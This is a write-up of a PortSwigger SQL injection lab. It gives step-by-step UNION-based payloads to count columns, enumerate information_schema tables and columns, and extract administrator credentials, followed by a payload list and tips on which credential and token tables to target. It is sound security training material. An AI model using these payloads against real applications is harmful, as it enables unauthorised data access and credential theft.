## Lab Goal

Perform a **UNION-based SQL Injection** to enumerate the database contents, identify the table containing user credentials, retrieve the administrator's username and password, and log in as the **administrator** user.

---

# Vulnerability

The application filters products using the `category` parameter.

Example request:

```http
GET /filter?category=Pets
```

The backend query is likely similar to:

```sql
SELECT name, description
FROM products
WHERE category='Pets';
```

Since the user input is concatenated directly into the SQL query, the parameter is vulnerable to SQL Injection.

---

# Discovery

Testing a single quote:

```sql
'
```

Request:

```http
GET /filter?category=Pets'
```

Response:

```
500 Internal Server Error
```

This confirms that the `category` parameter is injectable.

---

# Finding the Number of Columns

Determine how many columns the original query returns.

Test:

```sql
' ORDER BY 2--
```

Response:

```
200 OK
```

Next:

```sql
' ORDER BY 3--
```

Response:

```
500 Internal Server Error
```

This means the original query returns **2 columns**.

---

# Confirming UNION Injection

Test:

```sql
' UNION SELECT NULL,NULL--
```

Response:

```
200 OK
```

This confirms:

- UNION injection is possible.
- The column count is correct.

---

# Identifying Data Types

Replace the `NULL` values with strings:

```sql
' UNION SELECT 'test','test'--
```

Response:

```
200 OK
```

This confirms that **both columns accept string values**.

---

# Enumerating Database Tables

On non-Oracle databases, metadata is stored in the `information_schema` database.

To list table names:

```sql
' UNION SELECT 'test',table_name
FROM information_schema.tables--
```

The application displayed multiple table names.

Among them was a table containing user credentials:

```
users_lmzsta
```

---

# Enumerating Table Columns

After identifying the users table, enumerate its columns using:

```sql
SELECT column_name
FROM information_schema.columns
WHERE table_name='users_lmzsta';
```

The table contained:

```
username_oxyhge

password_ooezpn
```

---

# Retrieving User Credentials

Extract usernames and passwords:

```sql
' UNION SELECT password_ooezpn,username_oxyhge
FROM users_lmzsta--
```

The application displayed:

```
Administrator Username

Administrator Password
```

Use these credentials to log in as the **administrator**, completing the lab.

---

# Final SQL Query

Original query:

```sql
SELECT name, description
FROM products
WHERE category='Pets';
```

Injected query:

```sql
SELECT name, description
FROM products
WHERE category='Pets'

UNION

SELECT password_ooezpn,
       username_oxyhge
FROM users_lmzsta--
```

The UNION operator combines the application results with the contents of the users table.

---

# Why It Works

The database stores metadata describing its own structure.

Using:

```sql
information_schema.tables
```

allows us to discover table names.

Then:

```sql
information_schema.columns
```

reveals the column names inside those tables.

Once the table and column names are known, sensitive information can be extracted directly.

---

# Enumeration Workflow

```text
SQL Injection

        ↓

Find Column Count

        ↓

Confirm UNION

        ↓

Find Reflected Columns

        ↓

List Tables

        ↓

Identify Users Table

        ↓

List Columns

        ↓

Extract Credentials

        ↓

Login as Administrator
```

---

# Metadata Tables

## List Tables

```sql
SELECT table_name
FROM information_schema.tables;
```

---

## List Columns

```sql
SELECT column_name
FROM information_schema.columns
WHERE table_name='users_lmzsta';
```

---

# Key Learning Points

- `information_schema` stores database metadata.
- `information_schema.tables` reveals available tables.
- `information_schema.columns` reveals column names.
- Table and column names are often randomized in labs.
- Always enumerate the database before attempting data extraction.

---

# Bug Bounty Tips

After identifying a SQL Injection vulnerability:

Prioritize searching for tables related to:

```
users

accounts

admins

customers

tokens

api_keys

sessions
```

Interesting column names include:

```
username

email

password

password_hash

token

role

secret
```

Extract only the minimum amount of data required to demonstrate impact.

---

# Payloads Used

Detect SQL Injection:

```sql
'
```

Find number of columns:

```sql
' ORDER BY 2--
```

```sql
' ORDER BY 3--
```

Confirm UNION:

```sql
' UNION SELECT NULL,NULL--
```

Confirm string columns:

```sql
' UNION SELECT 'test','test'--
```

List database tables:

```sql
' UNION SELECT 'test',table_name
FROM information_schema.tables--
```

Extract credentials:

```sql
' UNION SELECT password_ooezpn,username_oxyhge
FROM users_lmzsta--
```

---

# PortSwigger Lab

**Topic:** Database Enumeration

**Technique:** UNION-Based SQL Injection

**Database:** Non-Oracle (MySQL/PostgreSQL/SQL Server)

**Lab:** SQL injection attack, listing the database contents on non-Oracle databases